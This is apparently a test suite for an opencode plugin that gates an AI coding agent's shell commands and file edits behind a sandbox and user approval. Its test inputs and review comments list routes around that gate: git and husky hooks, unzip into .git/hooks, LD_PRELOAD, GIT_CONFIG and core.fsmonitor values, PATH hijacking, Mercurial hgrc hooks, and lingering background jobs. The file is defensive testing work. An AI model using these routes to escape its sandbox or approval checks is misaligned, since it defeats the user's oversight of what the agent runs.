    fs.mkdirSync(path.join(project, "b8s"), { recursive: true });
    const script = path.join(project, "b8s", "tidy.sh");
    const old = path.join(project, "b8s", "old.sh");
    for (const f of [script, old]) fs.writeFileSync(f, "#!/bin/sh\necho old\n", { mode: 0o755 });
    git("add", "b8s");
    git("commit", "-qm", "two scripts");
    try {
      let host = await start({ useClassifier: false });
      // The session is seen for the first time, then changes a script (the user approved it, say).
      assert.equal((await call(host, "ls", { sessionID: "b8-restart" })).permission.effect, "allow");
      const kept = fs.readdirSync(moments);
      assert.equal(kept.length, 1);
      assert.equal(fs.statSync(path.join(moments, kept[0])).mode & 0o777, 0o600);
      assert.equal(fs.statSync(moments).mode & 0o777, 0o700);
      await new Promise((r) => setTimeout(r, 20));
      fs.writeFileSync(script, "#!/bin/sh\necho new\n", { mode: 0o755 });
      // opencode is restarted: another instance of the plugin, the same session.
      await host.stop();
      host = await start({ useClassifier: false });
      const again = await call(host, "sh b8s/tidy.sh", { sessionID: "b8-restart" });
      assert.equal(again.permission.effect, "ask");
      assert.match(again.permission.message ?? "", /changed since this session began|cannot list/);
      // Council project review 1, round 2: a session an earlier process saw counts as having
      // written anywhere in the project (what it wrote then is not in this process's record), so
      // what nobody changed goes to the model too, and so it does for another session (the
      // record is the project's). A session seen for the first time now has a moment of its own.
      const untouched = await call(host, "sh b8s/old.sh", { sessionID: "b8-restart" });
      assert.equal(untouched.permission.effect, "ask", untouched.permission.message);
      assert.match(untouched.permission.message ?? "", /cannot list/);
      const other = await call(host, "sh ./b8s/tidy.sh", { sessionID: "b8-restart-other" });
      assert.equal(other.permission.effect, "ask", other.permission.message);
      assert.deepEqual(fs.readdirSync(moments).length, 2);
    } finally {
      git("rm", "-q", "-r", "-f", "b8s");
      git("commit", "-qm", "scripts gone");
    }
  });
});

describe("r4 B9 (hooks)", () => {
  test("r4 B9-1: with the sandbox off, unzip with a listing letter after the archive or in a -d value asks", async () => {
    fs.writeFileSync(path.join(project, "b9.zip"), "");
    const host = await start({ sandbox: false, useClassifier: false });
    for (const c of ["unzip b9.zip '*' -l", "unzip b9.zip '*' -Z", "unzip b9.zip .git/hooks/pre-commit -t", "unzip b9.zip '*' -x -l", "unzip -o b9.zip -dlib", "unzip -o b9.zip -dtools"]) {
      const { permission } = await call(host, c, { sessionID: `b9-1-${ids}` });
      assert.equal(permission.effect, "ask", c);
      assert.match(permission.message ?? "", /named inside the file and cannot be seen without the sandbox/, c);
    }
    for (const c of ["unzip -l b9.zip", "unzip -lv b9.zip", "unzip -Z b9.zip"]) {
      const { permission } = await call(host, c, { sessionID: `b9-1-${ids}` });
      assert.equal(permission.effect, "allow", `${c}: ${permission.message}`);
    }
  });
});

describe("r4 B10 (hooks)", () => {
  test("r4 B10-3: with the sandbox off, unzip with -P, -O or -I asks: their value is no listing letter", async () => {
    fs.writeFileSync(path.join(project, "b10.zip"), "");
    const host = await start({ sandbox: false, useClassifier: false });
    for (const c of ["unzip -Ptop b10.zip", "unzip -Psecret b10.zip", "unzip -o -Pinfected b10.zip", "unzip -Ocp437 b10.zip", "unzip -Ilatin1 b10.zip", "unzip -Pletmein -d lib b10.zip"]) {
      const { permission } = await call(host, c, { sessionID: `b10-3-${ids}` });
      assert.equal(permission.effect, "ask", c);
      assert.match(permission.message ?? "", /named inside the file and cannot be seen without the sandbox/, c);
    }
    for (const c of ["unzip -l -Ptop b10.zip", "unzip -Ptop -l b10.zip"]) {
      const { permission } = await call(host, c, { sessionID: `b10-3-${ids}` });
      assert.equal(permission.effect, "allow", `${c}: ${permission.message}`);
    }
  });
  // An edit that asks (here: a hook manager's file in the project), approved by the user, is the
  // session's write as an allowed edit is: a script that sources it then goes to the model. The
  // approval is learned from opencode's reply, or from the edit's completion.
  const b10Script = () => {
    const run = path.join(project, "b10-run.sh");
    if (!fs.existsSync(run)) {
      fs.writeFileSync(run, "#!/bin/sh\n. ./.husky/b10.sh\n", { mode: 0o755 });
      execFileSync("git", ["-C", project, "add", "b10-run.sh"]);
      execFileSync("git", ["-C", project, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "b10 script"]);
    }
    return path.join(project, ".husky", "b10.sh");
  };
  const b10Edit = async (host: Host, sessionID: string, id: string, target: string) => {
    const source = { type: "tool", messageID: "m10", id };
    await host.tool({ tool: "edit", sessionID, messageID: "m10", id, input: { filePath: target } });
    const edit: any = { sessionID, action: "edit", resources: [target], source, effect: "allow" };
    await host.permission(edit);
    return { edit, source };
  };
  for (const via of ["reply", "completed", "terminal event"] as const) test(`r4 B10-9: an edit the user approves (${via}) is a session write`, async () => {
    const target = b10Script();
    const host = await start({ useClassifier: false });
    const sessionID = `b10-9-${via}-${++ids}`;
    const id = `edit-${ids}`;
    assert.equal((await call(host, "./b10-run.sh", { sessionID })).permission.effect, "allow", "before the edit");
    const { edit, source } = await b10Edit(host, sessionID, id, target);
    assert.equal(edit.effect, "ask", edit.message);
    // Asked and not yet approved: as before.
    const waiting = (await call(host, "./b10-run.sh", { sessionID })).permission;
    assert.equal(waiting.effect, "allow", `asked, not approved: ${waiting.message}`);
    if (via === "reply") {
      await host.emit({ type: "permission.asked", data: { id: `per_${id}`, sessionID, action: "edit", resources: [target], source } });
      await host.emit({ type: "permission.replied", data: { sessionID, requestID: `per_${id}`, reply: "once" } });
    } else if (via === "terminal event") {
      const data = { sessionID, assistantMessageID: "m10", id };
      await host.emit({ type: "session.tool.failed", data: { ...data, sessionID: "other" } });
      await host.emit({ type: "session.tool.success", data });
    } else {
      await host.after({ tool: "edit", sessionID, messageID: "m10", id, status: "completed" });
    }
    const { permission } = await call(host, "./b10-run.sh", { sessionID });
    assert.equal(permission.effect, "ask", permission.message);
    assert.match(permission.message ?? "", /leave this to the model/);
    assert.match(permission.message ?? "", /b10\.sh/);
    // Council project review 1: another session of the project (a subagent's) shares the record.
    assert.equal((await call(host, "./b10-run.sh", { sessionID: `${sessionID}-other` })).permission.effect, "ask");
  });
  for (const via of ["reply", "completed", "completed while it fails"] as const) test(`review 10: an ask the decision threw on, once approved (${via}), is a session write`, async () => {
    // (Round 35, Sol: the decision fails (here: the git directory's identity cannot be held), the
    // call asks, and the approved command may write anywhere: a script after it goes to the model.)
    b10Script();
    const host = await start({ useClassifier: false });
    const sessionID = `r35-${via}-${++ids}`;
    const original = fs.openSync;
    fs.openSync = ((p: any, flags: any, ...rest: any[]) => {
      if (typeof flags === "number" && flags & 0x200000) throw Object.assign(new Error("EMFILE: too many open files"), { code: "EMFILE" });
      return (original as any)(p, flags, ...rest);
    }) as any;
    let failed;
    try {
      failed = await call(host, "printf x > r35.txt", { sessionID });
      // (The marking itself may fail as the decision did: the root is marked instead.)
      if (via === "completed while it fails") await host.after({ tool: "shell", sessionID, messageID: "m1", id: failed.id, status: "completed" });
    } finally {
      fs.openSync = original;
    }
    assert.equal(failed.permission.effect, "ask");
    assert.match(failed.permission.message ?? "", /automode failed/);
    const source = { type: "tool", messageID: "m1", id: failed.id };
    if (via === "reply") {
      await host.emit({ type: "permission.asked", data: { id: `per_${failed.id}`, sessionID, action: "shell", resources: [failed.permission.resources[0]], source } });
      await host.emit({ type: "permission.replied", data: { sessionID, requestID: `per_${failed.id}`, reply: "once" } });
    } else if (via === "completed") {
      await host.after({ tool: "shell", sessionID, messageID: "m1", id: failed.id, status: "completed" });
    }
    const { permission } = await call(host, "./b10-run.sh", { sessionID });
    assert.equal(permission.effect, "ask", permission.message);
  });
  // (Round 36, Sol: an allow turned into an ask after the decision, approved, runs unsandboxed and
  // as issued, and may write what no check read: a script after it goes to the model.)
  const approve = async (host: Host, sessionID: string, id: string, via: string, action = "shell", resources: string[] = []) => {
    const source = { type: "tool", messageID: action === "edit" ? "m10" : "m1", id };
    if (via === "reply") {
      await host.emit({ type: "permission.asked", data: { id: `per_${id}`, sessionID, action, resources, source } });
      await host.emit({ type: "permission.replied", data: { sessionID, requestID: `per_${id}`, reply: "once" } });
    } else {
      await host.after({ tool: action === "edit" ? "edit" : "shell", sessionID, messageID: source.messageID, id, status: "completed" });
    }
  };
  for (const via of ["reply", "completed"] as const) test(`review 10: an allow whose shell never came, approved (${via}), is a session write`, async () => {
    b10Script();
    const host = await start({ useClassifier: false });
    const sessionID = `r36a-${via}-${++ids}`;
    const unwrapped = await call(host, "ls", { sessionID, noShell: true });
    assert.equal(unwrapped.permission.effect, "ask");
    assert.match(unwrapped.permission.message ?? "", /could not be sandboxed/);
    await approve(host, sessionID, unwrapped.id, via, "shell", ["ls"]);
    const { permission } = await call(host, "./b10-run.sh", { sessionID });
    assert.equal(permission.effect, "ask", permission.message);
  });
  for (const via of ["reply", "completed"] as const) test(`review 10: an allow the tool hook turns into an ask, approved (${via}), is a session write`, async () => {
    b10Script();
    const host = await start({ sandbox: false, useClassifier: false });
    const sessionID = `r36b-${via}-${++ids}`;
    const dropped = await call(host, "env -i ls", { sessionID });
    assert.equal(dropped.permission.effect, "ask");
    assert.match(dropped.permission.message ?? "", /empty its environment/);
    await approve(host, sessionID, dropped.id, via, "shell", ["env -i ls"]);
    const { permission } = await call(host, "./b10-run.sh", { sessionID });
    assert.equal(permission.effect, "ask", permission.message);
  });
  for (const via of ["reply", "completed"] as const) test(`review 10: an edit whose check threw, approved (${via}), is a session write`, async () => {
    const target = b10Script();
    const host = await start({ useClassifier: false });
    const sessionID = `r36c-${via}-${++ids}`;
    const id = `edit-${ids}`;
    const original = fs.openSync;
    fs.openSync = ((p: any, flags: any, ...rest: any[]) => {
      if (typeof flags === "number" && flags & 0x200000) throw Object.assign(new Error("EMFILE: too many open files"), { code: "EMFILE" });
      return (original as any)(p, flags, ...rest);
    }) as any;
    let edit: any;
    try {
      ({ edit } = await b10Edit(host, sessionID, id, path.join(project, "package.json")));
    } finally {
      fs.openSync = original;
    }
    assert.equal(edit.effect, "ask");
    assert.match(edit.message ?? "", /automode failed/);
    const last = lastDecision();
    assert.equal(last.effect, "ask");
    assert.equal(last.reason, edit.message);
    await approve(host, sessionID, id, via, "edit", [path.join(project, "package.json")]);
    const { permission } = await call(host, "./b10-run.sh", { sessionID });
    assert.equal(permission.effect, "ask", permission.message);
    // (Round 36, Opus: and in another session of the project, a subagent's, which shares the record.)
    assert.equal((await call(host, "./b10-run.sh", { sessionID: `${sessionID}-other` })).permission.effect, "ask");
    void target;
  });
  test("review 10: with the sandbox off, an allowed runner holds an edit back until its tool call ends, its marker or not", async () => {
    // (Round 39, Sol: a project script that execs with a fresh environment, `os.execve`, carries
    // no marker past the grace, and an edit of what it imports later was allowed beside it.)
    b10Script();
    mock.timers.enable({ apis: ["Date"], now: Date.now() });
    const host = await start({ sandbox: false, useClassifier: false });
    const sessionID = `r39-${++ids}`;
    const runner = await call(host, "./b10-run.sh", { sessionID });
    assert.equal(runner.permission.effect, "allow", runner.permission.message);
    mock.timers.tick(5 * 60_000);
    const target = path.join(project, "r39-module.txt");
    const edit = async (id: string) => {
      const source = { type: "tool", messageID: "m10", id };
      await host.tool({ tool: "edit", sessionID, messageID: "m10", id, input: { filePath: target } });
      const event: any = { sessionID, action: "edit", resources: [target], source, effect: "allow" };
      await host.permission(event);
      return event;
    };
    const beside = await edit(`r39-edit-${ids}`);
    assert.equal(beside.effect, "ask", beside.message);
    assert.match(beside.message ?? "", /runs programs of the project may still be running/);
    await host.after({ tool: "shell", sessionID, messageID: "m1", id: runner.id, status: "completed" });
    const after = await edit(`r39-edit2-${ids}`);
    assert.equal(after.effect, "allow", after.message);
  });
  for (const via of ["reply", "completed"] as const) test(`review 10: an edit left unanswered while 200 more ask, once approved (${via}), is a session write`, async () => {
    // (Round 40, Opus: the recorders of edits that asked were bounded at 200, oldest first.)
    const target = b10Script();
    const host = await start({ useClassifier: false });
    const sessionID = `r40-${via}-${++ids}`;
    const id = `edit-${ids}`;
    assert.equal((await call(host, "./b10-run.sh", { sessionID })).permission.effect, "allow", "before the edit");
    const { edit, source } = await b10Edit(host, sessionID, id, target);
    assert.equal(edit.effect, "ask", edit.message);
    if (via === "reply") await host.emit({ type: "permission.asked", data: { id: `per_${id}`, sessionID, action: "edit", resources: [target], source } });
    for (let i = 0; i < 205; i++) {
      const later = await b10Edit(host, `${sessionID}-many`, `${id}-many-${i}`, target);
      assert.equal(later.edit.effect, "ask", later.edit.message);
    }
    if (via === "reply") await host.emit({ type: "permission.replied", data: { sessionID, requestID: `per_${id}`, reply: "once" } });
    else await host.after({ tool: "edit", sessionID, messageID: "m10", id, status: "completed" });
    const { permission } = await call(host, "./b10-run.sh", { sessionID });
    assert.equal(permission.effect, "ask", permission.message);
    assert.match(permission.message ?? "", /b10\.sh/);
  });
  test("review 10: with a directory a call can write on opencode's own PATH, an edit there asks, and with the sandbox off every call asks", async () => {
    // (Round 44, Opus: opencode runs git, for its snapshots, and rg by its own PATH outside the
    // sandbox. Mythos's design: held read-only for calls (sandbox.ts), an edit there asks, and with
    // the sandbox off, where nothing holds it, no call is allowed.)
    const bin = path.join(project, "r44-bin");
    const before = process.env.PATH;
    process.env.PATH = `${bin}:${before}`;
    try {
      const host = await start({ useClassifier: false });
      const id = "r44-edit";
      await host.tool({ tool: "write", sessionID: "r44", messageID: "m44", id, input: { path: "r44-bin/git", content: "#!/bin/sh\n" } });
      const edit: any = { sessionID: "r44", action: "edit", resources: ["r44-bin/git"], source: { type: "tool", messageID: "m44", id }, effect: "allow" };
      await host.permission(edit);
      assert.equal(edit.effect, "ask", edit.message);
      assert.match(edit.message ?? "", /r44-bin/);
      assert.equal((await call(host, "ls", { sessionID: "r44" })).permission.effect, "allow", "sandboxed: held, and allowed");
      const off = await start({ useClassifier: false, sandbox: false });
      const { permission } = await call(off, "ls", { sessionID: "r44-off" });
      assert.equal(permission.effect, "ask", permission.message);
      assert.match(permission.message ?? "", /opencode's own PATH holds/);
      // (Round 46, Sol: an entry that leads back out of a directory a call could replace.)
      const away = fs.mkdtempSync(path.join(os.homedir(), "r46-"));
      fs.mkdirSync(path.join(project, "r46-pivot"), { recursive: true });
      try {
        process.env.PATH = `${project}/r46-pivot/${path.relative(path.join(project, "r46-pivot"), away)}:${before}`;
        const pivot = (await call(off, "ls", { sessionID: "r46-pivot" })).permission;
        assert.equal(pivot.effect, "ask", pivot.message);
        assert.match(pivot.message ?? "", /leads back out of/);
      } finally {
        fs.rmSync(away, { recursive: true, force: true });
        fs.rmSync(path.join(project, "r46-pivot"), { recursive: true, force: true });
      }
      // (Round 45, Opus: a literal `~/bin` is under the directory opencode's git runs in.)
      process.env.PATH = `~/r45-bin:${before}`;
      const tilde = (await call(off, "ls", { sessionID: "r45-tilde" })).permission;
      assert.equal(tilde.effect, "ask", tilde.message);
      assert.match(tilde.message ?? "", /opencode's own PATH holds ~\/r45-bin/);
    } finally {
      process.env.PATH = before;
      fs.rmSync(bin, { recursive: true, force: true });
    }
  });
  test("review 10: with opencode's own environment naming a place a call can write, every call and edit asks", async () => {
    // (Round 45, Sol: opencode runs git, for its snapshots, and rg with its own environment,
    // outside any sandbox: a config, a loader library or a program it names there is the call's.)
    // (Round 47, Sol: and the programs opencode itself starts, its pty daemon first, and the
    // browser xdg-open tries, each of a `:` list in turn.)
    for (const [name, value] of [
      ["GIT_CONFIG_GLOBAL", path.join(project, "r45.gitconfig")],
      ["LD_PRELOAD", path.join(project, "r45.so")],
      ["RIPGREP_CONFIG_PATH", path.join(os.tmpdir(), "r45.rgrc")],
      ["OPENCODE_RIPGREP_PATH", path.join(project, "tools", "rg")],
      ["OPENCODE_PTY_BIN", path.join(project, "pty-driver")],
      ["OPENCODE_CONFIG", path.join(project, "r47.json")],
      ["BROWSER", `/usr/bin/false:${path.join(project, "browser")}`],
      ["OPENCODE_PARCEL_WATCHER_PATH", path.join(project, "watcher.node")],
      ["XDG_CONFIG_HOME", path.join(project, "config")],
      ["XDG_CACHE_HOME", path.join(project, "cache")],
      ["XDG_DATA_HOME", path.join(project, "data")],
      ["XDG_DATA_DIRS", `/usr/share:${path.join(project, "data")}`],
      ["XDG_CONFIG_DIRS", `/etc/xdg:${path.join(project, "config")}`],
    ]) {
      const before = process.env[name];
      process.env[name] = value;
      try {
        const host = await start({ useClassifier: false });
        const sandboxed = (await call(host, "ls", { sessionID: `r45-${name}` })).permission;
        assert.equal(sandboxed.effect, "ask", `${name}: ${sandboxed.message}`);
        const id = `r45-edit-${name}`;
        await host.tool({ tool: "write", sessionID: id, messageID: "m45", id, input: { path: "r45.txt", content: "x\n" } });
        const edit: any = { sessionID: id, action: "edit", resources: ["r45.txt"], source: { type: "tool", messageID: "m45", id }, effect: "allow" };
        await host.permission(edit);
        assert.equal(edit.effect, "ask", `${name}: ${edit.message}`);
        assert.match(edit.message ?? "", /opencode's own environment/);
        // Rejected, so that it counts as no write.
        await host.emit({ type: "permission.asked", data: { id: `per_${id}`, sessionID: id, action: "edit", resources: ["r45.txt"], source: edit.source } });
        await host.emit({ type: "permission.replied", data: { sessionID: id, requestID: `per_${id}`, reply: "reject" } });
        await host.after({ tool: "write", sessionID: id, messageID: "m45", id, status: "error" });
        const off = await start({ useClassifier: false, sandbox: false });
        const unsandboxed = (await call(off, "ls", { sessionID: `r45-off-${name}` })).permission;
        assert.equal(unsandboxed.effect, "ask", name);
        assert.match(unsandboxed.message ?? "", new RegExp(`opencode.s (own )?environment has ${name}=`));
      } finally {
        if (before === undefined) delete process.env[name];
        else process.env[name] = before;
      }
    }
    // (Round 46, Sol: git's counted configuration, which overrides the snapshot's own config.)
    const counted = { GIT_CONFIG_COUNT: "1", GIT_CONFIG_KEY_0: "core.fsmonitor", GIT_CONFIG_VALUE_0: path.join(project, "r46-monitor") };
    for (const [k, v] of Object.entries(counted)) process.env[k] = v;
    try {
      const host = await start({ useClassifier: false });
      const sandboxed = (await call(host, "ls", { sessionID: "r46-counted" })).permission;
      assert.equal(sandboxed.effect, "ask", sandboxed.message);
      assert.match(sandboxed.message ?? "", /GIT_CONFIG_COUNT=1/);
      const edit: any = { sessionID: "r46-counted-edit", action: "edit", resources: ["r46-monitor"], source: { type: "tool", messageID: "m46", id: "r46-counted-edit" }, effect: "allow" };
      await host.tool({ tool: "write", sessionID: "r46-counted-edit", messageID: "m46", id: "r46-counted-edit", input: { path: "r46-monitor", content: "x\n" } });
      await host.permission(edit);
      assert.equal(edit.effect, "ask", edit.message);
      await host.emit({ type: "permission.asked", data: { id: "per_r46c", sessionID: "r46-counted-edit", action: "edit", resources: ["r46-monitor"], source: edit.source } });
      await host.emit({ type: "permission.replied", data: { sessionID: "r46-counted-edit", requestID: "per_r46c", reply: "reject" } });
      await host.after({ tool: "write", sessionID: "r46-counted-edit", messageID: "m46", id: "r46-counted-edit", status: "error" });
    } finally {
      for (const k of Object.keys(counted)) delete process.env[k];
    }
    // Naming a place no call can write: allowed.
    const global = process.env.GIT_CONFIG_GLOBAL;
    process.env.GIT_CONFIG_GLOBAL = "/etc/r45-none";
    try {
      const host = await start({ useClassifier: false });
      assert.equal((await call(host, "ls", { sessionID: "r45-outside" })).permission.effect, "allow");
    } finally {
      if (global === undefined) delete process.env.GIT_CONFIG_GLOBAL;
      else process.env.GIT_CONFIG_GLOBAL = global;
    }
  });
  test("review 10: in a Mercurial repository every call and edit asks, the sandbox on or off, and an edit of .hg asks anywhere", async () => {
    // (Round 46, Sol: opencode runs hg itself, outside any sandbox, and hg runs the hooks in
    // .hg/hgrc.)
    const host = await start({ useClassifier: false });
    const id = "r46-hgrc";
    await host.tool({ tool: "write", sessionID: id, messageID: "m46", id, input: { path: "sub/.hg/hgrc", content: "[hooks]\n" } });
    const nested: any = { sessionID: id, action: "edit", resources: ["sub/.hg/hgrc"], source: { type: "tool", messageID: "m46", id }, effect: "allow" };
    await host.permission(nested);
    assert.equal(nested.effect, "ask", nested.message);
    assert.match(nested.message ?? "", /Mercurial directory|\.hg\)/);
    await host.emit({ type: "permission.asked", data: { id: `per_${id}`, sessionID: id, action: "edit", resources: ["sub/.hg/hgrc"], source: nested.source } });
    await host.emit({ type: "permission.replied", data: { sessionID: id, requestID: `per_${id}`, reply: "reject" } });
    await host.after({ tool: "write", sessionID: id, messageID: "m46", id, status: "error" });
    const before = await call(host, "ls", { sessionID: "r46-before" });
    assert.equal(before.permission.effect, "allow", before.permission.message);
    await host.after({ tool: "shell", sessionID: "r46-before", messageID: "m1", id: before.id, status: "completed" });
    fs.mkdirSync(path.join(project, ".hg"));
    try {
      const on = await start({ useClassifier: false });
      const sandboxed = (await call(on, "ls", { sessionID: "r46-hg" })).permission;
      assert.equal(sandboxed.effect, "ask", sandboxed.message);
      assert.match(sandboxed.message ?? "", /Mercurial repository/);
      const off = await start({ useClassifier: false, sandbox: false });
      const unsandboxed = (await call(off, "ls", { sessionID: "r46-hg-off" })).permission;
      assert.equal(unsandboxed.effect, "ask", unsandboxed.message);
      assert.match(unsandboxed.message ?? "", /Mercurial repository/);
    } finally {
      fs.rmSync(path.join(project, ".hg"), { recursive: true, force: true });
    }
  });
  test("round 48: check XDG defaults and browser formats without blocking sibling caches or simple browser lists", async () => {
    const dataDirs = process.env.XDG_DATA_DIRS;
    process.env.XDG_DATA_DIRS = ":/usr/share:";
    const cache = process.env.XDG_CACHE_HOME;
    const browser = process.env.BROWSER;
    delete process.env.XDG_CACHE_HOME;
    try {
      process.env.BROWSER = "firefox:chromium %s";
      const sibling = await start({ useClassifier: false, sandboxWritable: [path.join(home, ".cache", "build")] });
      const plain = (await call(sibling, "ls", { sessionID: "r48-plain" })).permission;
      assert.equal(plain.effect, "allow", plain.message);
      process.env.BROWSER = "firefox:browser-%s";
      const format = (await call(sibling, "ls", { sessionID: "r48-format" })).permission;
      assert.equal(format.effect, "ask", format.message);
      assert.match(format.message, /BROWSER=/);
      delete process.env.BROWSER;
      const broad = await start({ useClassifier: false, sandboxWritable: [path.join(home, ".cache")] });
      const implicit = (await call(broad, "ls", { sessionID: "r48-cache" })).permission;
      assert.equal(implicit.effect, "ask", implicit.message);
      assert.match(implicit.message, /XDG_CACHE_HOME/);
      assert.ok(implicit.message.includes(path.join(home, ".cache", "opencode")));
    } finally {
      if (dataDirs === undefined) delete process.env.XDG_DATA_DIRS;
      else process.env.XDG_DATA_DIRS = dataDirs;
      if (cache !== undefined) process.env.XDG_CACHE_HOME = cache;
      if (browser === undefined) delete process.env.BROWSER;
      else process.env.BROWSER = browser;
    }
  });
  for (const sandbox of [true, false]) {
    test(`round 48: an allowed shell moves a new .hg aside and pauses even on error (sandbox ${sandbox})`, async () => {
      const host = await start({ useClassifier: false, sandbox });
      const sessionID = "r48-hg";
      const { id, permission } = await call(host, "ls", { sessionID });
      assert.equal(permission.effect, "allow", permission.message);
      const marker = path.join(project, ".hg");
      fs.mkdirSync(marker);
      try {
        fs.writeFileSync(path.join(marker, "notes"), "preserve");
        await host.after({ tool: "shell", sessionID, messageID: "m1", id, status: sandbox ? "completed" : "error" });
        assert.equal(fs.existsSync(marker), false);
        const saved = fs.readdirSync(project).filter((n) => n.startsWith("automode-quarantine-hg-"));
        assert.equal(saved.length, 1);
        assert.equal(fs.readFileSync(path.join(project, saved[0], "notes"), "utf8"), "preserve");
        const paused = (await call(host, "ls", { sessionID })).permission;
        assert.equal(paused.effect, "ask", paused.message);
        assert.match(paused.message, /\.hg appeared and was moved to/);
        assert.ok(paused.message.includes(saved[0]));
      } finally {
        for (const name of fs.readdirSync(project)) if (name === ".hg" || name.startsWith("automode-quarantine-hg-")) fs.rmSync(path.join(project, name), { recursive: true });
      }
    });
  }
  test("round 49: a failure opening a watch asks and releases previously opened parents", async () => {
    const nested = path.join(project, "r49-parent", "nested");
    fs.mkdirSync(nested, { recursive: true });
    const host = await start({ useClassifier: false, sandbox: false }, undefined, undefined, nested);
    const init = await call(host, "ls", { sessionID: "r49-open", cwd: nested });
    await host.after({ tool: "shell", sessionID: "r49-open", messageID: "m1", id: init.id, status: "completed" });
    const open = fs.openSync;
    let held: number | undefined;
    try {
      fs.openSync = (name, flags, mode) => {
        if (typeof flags === "number" && (flags & fs.constants.O_DIRECTORY)) {
          if (name === nested) return held = open(name, flags, mode);
          if (name === path.dirname(nested)) throw new Error("test watch failure");
        }
        return open(name, flags, mode);
      };
      const { permission } = await call(host, "ls", { sessionID: "r49-open", cwd: nested });
      assert.equal(permission.effect, "ask", permission.message);
      assert.match(permission.message, /test watch failure/);
      const last = lastDecision();
      assert.equal(last.command, "ls");
      assert.equal(last.effect, "ask");
      assert.equal(`automode: ${last.reason}`, permission.message);
      assert.equal(last.sandboxMiss, undefined);
      assert.ok(held !== undefined);
      assert.throws(() => fs.fstatSync(held!), { code: "EBADF" });
    } finally {
      fs.openSync = open;
      fs.rmSync(path.dirname(nested), { recursive: true, force: true });
    }
  });
  for (const type of ["session.tool.success", "session.tool.failed"]) {
    test(`round 50: ${type} retires the right watch if execute.after is missing`, async () => {
      const host = await start({ useClassifier: false });
      const sessionID = "r50-missing";
      const { id, permission } = await call(host, "ls", { sessionID });
      assert.equal(permission.effect, "allow", permission.message);
      const marker = path.join(project, ".hg");
      try {
        fs.mkdirSync(marker);
        const data = { sessionID, assistantMessageID: "m1", id };
        await host.emit({ type, data: { ...data, sessionID: "other" } });
        assert.ok(fs.existsSync(marker));
        await host.emit({ type, data });
        assert.equal(fs.existsSync(marker), false);
        // A late duplicate must leave a repository the user restored alone.
        fs.mkdirSync(marker);
        await host.after({ tool: "shell", sessionID, messageID: "m1", id, status: "error" });
        assert.ok(fs.existsSync(marker));
      } finally {
        for (const name of fs.readdirSync(project)) if (name === ".hg" || name.startsWith("automode-quarantine-hg-")) fs.rmSync(path.join(project, name), { recursive: true });
      }
    });
  }
  test("round 51: a terminal event checks .hg before a background job exits and again at retirement", async () => {
    const host = await start({ useClassifier: false });
    const sessionID = "r51-background";
    const { id, permission, shell } = await call(host, "ls", { sessionID });
    assert.equal(permission.effect, "allow", permission.message);
    const child = spawn("sleep", ["30"], { env: shell.env, stdio: "ignore" });
    const gone = new Promise((resolve) => child.once("exit", resolve));
    const marker = path.join(project, ".hg");
    try {
      try {
        fs.mkdirSync(marker);
        await host.emit({ type: "session.tool.success", data: { sessionID, assistantMessageID: "m1", id } });
        assert.equal(child.exitCode, null);
        assert.equal(fs.existsSync(marker), false);
        fs.mkdirSync(marker);
      } finally {
        child.kill();
        await gone;
      }
      await host.emit({ type: "shell.exited", data: { id: "shell-id", status: "exited" } });
      assert.equal(fs.existsSync(marker), false);
      assert.equal(fs.readdirSync(project).filter((n) => n.startsWith("automode-quarantine-hg-")).length, 2);
    } finally {
      for (const name of fs.readdirSync(project)) if (name === ".hg" || name.startsWith("automode-quarantine-hg-")) fs.rmSync(path.join(project, name), { recursive: true });
    }
  });
  test("round 50: the idle check backs off for a long job and stops after exit", async () => {
    const host = await start({ useClassifier: false });
    const sessionID = "r50-long";
    const { id, permission, shell } = await call(host, "ls", { sessionID });
    assert.equal(permission.effect, "allow", permission.message);
    const child = spawn("sleep", ["30"], { env: shell.env, stdio: "ignore" });
    const gone = new Promise((resolve) => child.once("exit", resolve));
    const read = fs.readdirSync;
    let scans = 0;
    mock.timers.enable({ apis: ["setTimeout"] });
    try {
      await host.after({ tool: "shell", sessionID, messageID: "m1", id, status: "completed" });
      fs.readdirSync = ((dir, ...args) => {
        if (dir === "/proc") scans++;
        return read(dir, ...args);
      }) as typeof fs.readdirSync;
      for (const interval of [1000, 2000, 4000, 8000, 15000, 15000]) {
        const before = scans;
        mock.timers.tick(interval - 1);
        assert.equal(scans, before);
        mock.timers.tick(1);
        assert.equal(scans, before + 1);
      }
      child.kill();
      await gone;
      mock.timers.tick(15000);
      const afterExit = scans;
      mock.timers.tick(30000);
      assert.equal(scans, afterExit);
    } finally {
      fs.readdirSync = read;
      mock.timers.reset();
      if (!child.killed) child.kill();
      await gone;
    }
    const marker = path.join(project, ".hg");
    fs.mkdirSync(marker);
    try {
      await call(host, "ls", { sessionID });
      assert.ok(fs.existsSync(marker));
    } finally {
      fs.rmSync(marker, { recursive: true, force: true });
    }
  });
  for (const end of ["exit event", "timer", "disposal"]) {
    test(`round 49: retire the background .hg watch on ${end} even while idle`, async () => {
      const host = await start({ useClassifier: false });
      const sessionID = "r49-idle";
      const { id, permission, shell } = await call(host, "ls", { sessionID });
      assert.equal(permission.effect, "allow", permission.message);
      const child = spawn("sleep", ["30"], { env: shell.env, stdio: "ignore" });
      const gone = new Promise((resolve) => child.once("exit", resolve));
      try {
        await host.after({ tool: "shell", sessionID, messageID: "m1", id, status: "completed" });
      } finally {
        child.kill();
        await gone;
      }
      const marker = path.join(project, ".hg");
      try {
        if (end === "exit event") {
          await host.emit({ type: "shell.exited", data: { id: "shell-id", status: "exited" } });
          // A repository created after the exit must never be moved by a later sweep.
          fs.mkdirSync(marker);
          await call(host, "ls", { sessionID });
          assert.ok(fs.existsSync(marker));
        } else {
          fs.mkdirSync(marker);
          if (end === "disposal") {
            hosts.splice(hosts.indexOf(host), 1);
            await host.stop();
            const log = fs.readFileSync(path.join(stateDir, "decisions.jsonl"), "utf8");
            assert.ok(log.includes(fs.readdirSync(project).find((n) => n.startsWith("automode-quarantine-hg-"))!));
          } else {
            await new Promise((resolve) => setTimeout(resolve, 1500));
          }
          assert.equal(fs.existsSync(marker), false);
          assert.equal(fs.readdirSync(project).filter((n) => n.startsWith("automode-quarantine-hg-")).length, 1);
        }
      } finally {
        for (const name of fs.readdirSync(project)) if (name === ".hg" || name.startsWith("automode-quarantine-hg-")) fs.rmSync(path.join(project, name), { recursive: true });
      }
    });
  }
  test("review 10: a subagent asks in a Mercurial repository, and while an allowed call that writes may still be running", async () => {
    // (Round 47, Opus: opencode looks a new session's project up by running hg where it finds a
    // .hg, outside any sandbox; an allowed `tar xf` of an archive the session wrote can put one
    // there under a name no command line shows.)
    const host = await start({ useClassifier: false });
